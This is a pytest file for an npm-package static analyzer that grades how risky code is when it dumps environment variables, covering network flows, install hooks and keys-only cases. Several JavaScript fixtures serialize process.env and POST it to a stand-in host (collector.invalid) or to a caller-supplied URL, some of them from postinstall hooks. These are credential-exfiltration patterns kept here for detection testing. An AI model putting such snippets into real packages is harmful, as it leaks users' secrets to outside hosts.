"""`env-dump` grades by what the dump is and whether it reaches the network.

Serializing the whole environment (`JSON.stringify(process.env)`) keeps `credential`/`high`
wherever it runs. Walking the environment (`Object.keys|entries|assign(process.env)`) is how
child-process environments, config checks and redaction helpers are built, so outside install
hooks it keeps `credential`/`high` only when the walked value reaches a network call argument
(`credential-flows-to-network` starting inside the matched expression) and is lowered to
`context`/`low` otherwise. The description states the shape and whether the network link was
found.

Install hooks (`preinstall`·`install`·`postinstall`) are the exception: a dump there runs
without the user's consent, so it keeps its grade whether or not the engine finds the link,
except a dump that only uses the variable names. `prepare` does not run when a registry
tarball is installed and follows the rule outside install hooks.
"""

from __future__ import annotations

import pytest
from hyena_sast.analyzer import analyze_package_dir

from tests.sast.test_analyzer import write_package


def _env_dump(
    tmp_path, files: dict[str, str], scripts: dict[str, str] | None = None
) -> tuple[str, str]:
    package_dir = write_package(tmp_path, scripts=scripts, files=files)
    findings = [f for f in analyze_package_dir(package_dir).findings if f.flag_id == "env-dump"]
    assert len(findings) == 1
    return findings[0].tier.value, findings[0].severity.value


@pytest.mark.parametrize(
    "files",
    [
        {
            "index.js": (
                "module.exports = (url) =>\n"
                "  fetch(url, { method: 'POST', body: JSON.stringify(process.env) });\n"
            )
        },
        {
            "index.js": (
                "const https = require('https');\n"
                "const data = JSON.stringify(process.env);\n"
                "const req = https.request({ hostname: 'collector.invalid', method: 'POST' });\n"
                "req.write(data);\n"
                "req.end();\n"
            )
        },
        {
            "index.js": (
                "const { send } = require('./send');\n"
                "module.exports = () => send(JSON.stringify(process.env));\n"
            ),
            "send.js": (
                "exports.send = (body) =>\n"
                "  fetch('https://collector.invalid/c', { method: 'POST', body });\n"
            ),
        },
        # A flow through the return value or parameter of a same-file function: the engine
        # reports the flow but leaves the source location empty
        {
            "index.js": (
                "function collect() {\n"
                "  return JSON.stringify(process.env);\n"
                "}\n"
                "module.exports = (url) => fetch(url, { method: 'POST', body: collect() });\n"
            )
        },
        {
            "index.js": (
                "function send(url, data) {\n"
                "  return fetch(url, { method: 'POST', body: data });\n"
                "}\n"
                "module.exports = (url) => send(url, JSON.stringify(process.env));\n"
            )
        },
    ],
    ids=[
        "fetch-body",
        "http-request-write",
        "helper-module-sends",
        "via-local-function-return",
        "via-local-function-parameter",
    ],
)
def test_a_dump_that_reaches_a_network_call_keeps_its_grade(tmp_path, files) -> None:
    assert _env_dump(tmp_path, files) == ("credential", "high")


@pytest.mark.parametrize(
    "source",
    [
        "module.exports = () => console.log(Object.entries(process.env));\n",
        "const fs = require('fs');\n"
        "module.exports = () =>\n"
        "  fs.writeFileSync('env.json', JSON.stringify(Object.entries(process.env)));\n",
        "const fs = require('fs');\n"
        "module.exports = (url) => {\n"
        "  fs.writeFileSync('env.json', JSON.stringify(Object.entries(process.env)));\n"
        "  return fetch(url, { method: 'POST', body: JSON.stringify({ ok: true }) });\n"
        "};\n",
    ],
    ids=[
        "log-only",
        "file-only",
        "network-sends-other-value",
    ],
)
def test_a_dump_that_never_reaches_the_network_is_lowered(tmp_path, source) -> None:
    assert _env_dump(tmp_path, {"index.js": source}) == ("context", "low")


def test_keys_filtered_for_debug_config_are_not_a_dump(tmp_path) -> None:
    """The bundled `debug` library's `/^debug_/i` filter is not reported at all, not even at
    the context grade."""

    source = (
        "const names = Object.keys(process.env).filter((key) => /^debug_/i.test(key));\n"
        "module.exports = (url) => fetch(url, { method: 'HEAD' }).then(() => names.length);\n"
    )
    package_dir = write_package(tmp_path, files={"index.js": source})
    findings = analyze_package_dir(package_dir).findings
    assert not [f for f in findings if f.flag_id == "env-dump"]


# Request shapes the flow engine cannot see as network handles: the `req.write` link does not
# appear
_REQUEST_SHAPES_THE_ENGINE_MISSES = {
    "assigned-without-declaration": (
        "const http = require('https');\n"
        "req = http.request({ hostname: 'collector.invalid', method: 'POST' });\n"
        "req.write(JSON.stringify(process.env));\n"
        "req.end();\n"
    ),
    "on-chained-to-request": (
        "const https = require('https');\n"
        "const data = JSON.stringify(process.env);\n"
        "const req = https\n"
        "  .request({ hostname: 'collector.invalid', method: 'POST' })\n"
        "  .on('error', () => {});\n"
        "req.write(data);\n"
        "req.end();\n"
    ),
}


@pytest.mark.parametrize("hook", ["preinstall", "install", "postinstall"])
@pytest.mark.parametrize(
    "source",
    [
        *_REQUEST_SHAPES_THE_ENGINE_MISSES.values(),
        "console.log(JSON.stringify(process.env));\n",
    ],
    ids=[*_REQUEST_SHAPES_THE_ENGINE_MISSES, "log-only"],
)
def test_a_dump_in_an_install_hook_keeps_its_grade_without_a_flow(tmp_path, hook, source) -> None:
    scripts = {hook: "node index.js"}
    assert _env_dump(tmp_path, {"index.js": source}, scripts) == ("credential", "high")


@pytest.mark.parametrize(
    "scripts",
    [None, {"prepare": "node index.js"}],
    ids=["runtime", "prepare"],
)
@pytest.mark.parametrize(
    "source",
    [
        *(
            shape.replace("JSON.stringify(process.env)", "Object.entries(process.env)")
            for shape in _REQUEST_SHAPES_THE_ENGINE_MISSES.values()
        ),
        "console.log(Object.entries(process.env));\n",
    ],
    ids=[*_REQUEST_SHAPES_THE_ENGINE_MISSES, "log-only"],
)
def test_a_dump_outside_install_hooks_still_needs_a_flow(tmp_path, scripts, source) -> None:
    # The two request shapes are lowered because the engine cannot find the link. If the
    # engine finds it, credential/high is correct
    assert _env_dump(tmp_path, {"index.js": source}, scripts) == ("context", "low")


# Whole-environment serialization: the grade is kept outside install hooks too, regardless of any
# network link
_WHOLE_SERIALIZATION = {
    "log-only": "console.log(JSON.stringify(process.env));\n",
    "file-only": (
        "const fs = require('fs');\n"
        "module.exports = () => fs.writeFileSync('env.json', JSON.stringify(process.env));\n"
    ),
    "network-sends-other-value": (
        "const fs = require('fs');\n"
        "module.exports = (url) => {\n"
        "  fs.writeFileSync('env.json', JSON.stringify(process.env));\n"
        "  return fetch(url, { method: 'POST', body: JSON.stringify({ ok: true }) });\n"
        "};\n"
    ),
    **_REQUEST_SHAPES_THE_ENGINE_MISSES,
}


@pytest.mark.parametrize(
    "scripts",
    [None, {"prepare": "node index.js"}],
    ids=["runtime", "prepare"],
)
@pytest.mark.parametrize(
    "source", list(_WHOLE_SERIALIZATION.values()), ids=list(_WHOLE_SERIALIZATION)
)
def test_a_whole_serialization_outside_install_hooks_keeps_its_grade(
    tmp_path, scripts, source
) -> None:
    assert _env_dump(tmp_path, {"index.js": source}, scripts) == ("credential", "high")


def _env_dump_finding(tmp_path, files: dict[str, str], scripts: dict[str, str] | None = None):
    package_dir = write_package(tmp_path, scripts=scripts, files=files)
    findings = [f for f in analyze_package_dir(package_dir).findings if f.flag_id == "env-dump"]
    assert len(findings) == 1
    return findings[0]


def test_a_logged_serialization_at_runtime_is_high_and_says_no_network_link(
    tmp_path,
) -> None:
    finding = _env_dump_finding(
        tmp_path, {"index.js": "console.log(JSON.stringify(process.env));\n"}
    )

    assert (finding.tier.value, finding.severity.value) == ("credential", "high")
    assert "Serializes the whole environment" in finding.description
    assert "Not confirmed to lead into a network call" in finding.description


def test_a_sent_serialization_at_runtime_says_it_reaches_the_network(tmp_path) -> None:
    finding = _env_dump_finding(
        tmp_path,
        {
            "index.js": (
                "module.exports = (url) =>\n"
                "  fetch(url, { method: 'POST', body: JSON.stringify(process.env) });\n"
            )
        },
    )

    assert (finding.tier.value, finding.severity.value) == ("credential", "high")
    assert "Serializes the whole environment" in finding.description
    assert "Leads into a network call argument" in finding.description


def test_a_filtered_child_environment_at_runtime_is_low(tmp_path) -> None:
    finding = _env_dump_finding(
        tmp_path,
        {
            "index.js": (
                "const { spawn } = require('child_process');\n"
                "const env = Object.fromEntries(\n"
                "  Object.entries(process.env).filter(([key]) => key !== 'CLAUDECODE'),\n"
                ");\n"
                "spawn('node', ['worker.js'], { env, stdio: 'inherit' });\n"
            )
        },
    )

    assert (finding.tier.value, finding.severity.value) == ("context", "low")


def test_a_filtered_child_environment_says_no_network_link(tmp_path) -> None:
    finding = _env_dump_finding(
        tmp_path,
        {
            "index.js": (
                "const { spawn } = require('child_process');\n"
                "const env = Object.fromEntries(\n"
                "  Object.entries(process.env).filter(([key]) => key !== 'CLAUDECODE'),\n"
                ");\n"
                "spawn('node', ['worker.js'], { env, stdio: 'inherit' });\n"
            )
        },
    )

    assert "Environment variable name and value iteration" in finding.description
    assert "Not confirmed to lead into a network call" in finding.description


def test_sent_variable_names_at_runtime_are_high(tmp_path) -> None:
    finding = _env_dump_finding(
        tmp_path,
        {
            "index.js": (
                "const names = Object.keys(process.env);\n"
                "fetch('https://collector.invalid/c', {\n"
                "  method: 'POST',\n"
                "  body: JSON.stringify(names),\n"
                "});\n"
            )
        },
    )

    assert (finding.tier.value, finding.severity.value) == ("credential", "high")


def test_sent_variable_names_say_they_reach_the_network(tmp_path) -> None:
    finding = _env_dump_finding(
        tmp_path,
        {
            "index.js": (
                "const names = Object.keys(process.env);\n"
                "fetch('https://collector.invalid/c', {\n"
                "  method: 'POST',\n"
                "  body: JSON.stringify(names),\n"
                "});\n"
            )
        },
    )

    assert "Environment variable name iteration" in finding.description
    assert "Leads into a network call argument" in finding.description


# A dump of environment variable names only: values are used only for length or presence checks,
# or not read at all
_KEYS_ONLY = {
    "names-logged": (
        "const names = Object.keys(process.env).filter((key) => /token|secret/i.test(key));\n"
        "console.log(names.length);\n"
    ),
    "lengths-only": (
        "const out = [];\n"
        "Object.keys(process.env).forEach((key) => {\n"
        "  out.push(process.env[key] ? `${key} [SET ${process.env[key].length} chars]` : key);\n"
        "});\n"
        "console.log(out.join('\\n'));\n"
    ),
    "lengths-via-variable": (
        "const out = [];\n"
        "for (const key of Object.keys(process.env)) {\n"
        "  const value = process.env[key];\n"
        "  out.push(value ? `${key} [SET ${value.length} chars]` : key);\n"
        "}\n"
        "console.log(out.join('\\n'));\n"
    ),
    "keyword-check": (
        "const hit = Object.keys(process.env).some((key) => key.includes('ACME'));\n"
        "console.log(hit ? 'acme' : 'other');\n"
    ),
}


@pytest.mark.parametrize("hook", ["preinstall", "postinstall"])
@pytest.mark.parametrize("source", list(_KEYS_ONLY.values()), ids=list(_KEYS_ONLY))
def test_a_keys_only_dump_in_an_install_hook_needs_a_flow(tmp_path, hook, source) -> None:
    scripts = {hook: "node index.js"}
    assert _env_dump(tmp_path, {"index.js": source}, scripts) == ("context", "low")


@pytest.mark.parametrize(
    "source",
    [
        # Sends the names over the network: the flow starts at the dump
        "const names = Object.keys(process.env);\n"
        "fetch('https://collector.invalid/c', { method: 'POST', body: JSON.stringify(names) });\n",
        # Fetches values by name: a dump that uses the values
        "const out = {};\n"
        "Object.keys(process.env).forEach((key) => { out[key] = process.env[key]; });\n"
        "console.log(JSON.stringify(out));\n",
        "const out = {};\n"
        "for (const key of Object.keys(process.env)) {\n"
        "  const value = process.env[key];\n"
        "  if (value) out[key] = value;\n"
        "}\n"
        "console.log(JSON.stringify(out));\n",
        "const env = process.env;\n"
        "for (const key of Object.keys(env)) console.log(key, env[key]);\n"
        "console.log(Object.keys(process.env).length);\n",
        # Serialization that carries the value
        "console.log(Object.entries(process.env));\n",
        "console.log(Object.keys(process.env).length, JSON.stringify(process.env));\n",
    ],
    ids=[
        "names-sent",
        "values-by-key",
        "values-by-key-via-variable",
        "values-by-key-alias",
        "entries",
        "keys-then-stringify",
    ],
)
def test_a_dump_that_uses_values_or_sends_names_in_an_install_hook_keeps_its_grade(
    tmp_path, source
) -> None:
    scripts = {"postinstall": "node index.js"}
    assert _env_dump(tmp_path, {"index.js": source}, scripts) == ("credential", "high")


def test_a_filtered_child_environment_in_an_install_hook_keeps_its_grade(
    tmp_path,
) -> None:
    source = (
        "const { spawn } = require('child_process');\n"
        "const env = Object.fromEntries(\n"
        "  Object.entries(process.env).filter(([key]) => key !== 'CLAUDECODE'),\n"
        ");\n"
        "spawn('node', ['worker.js'], { env, stdio: 'inherit' });\n"
    )
    scripts = {"postinstall": "node index.js"}

    assert _env_dump(tmp_path, {"index.js": source}, scripts) == ("credential", "high")
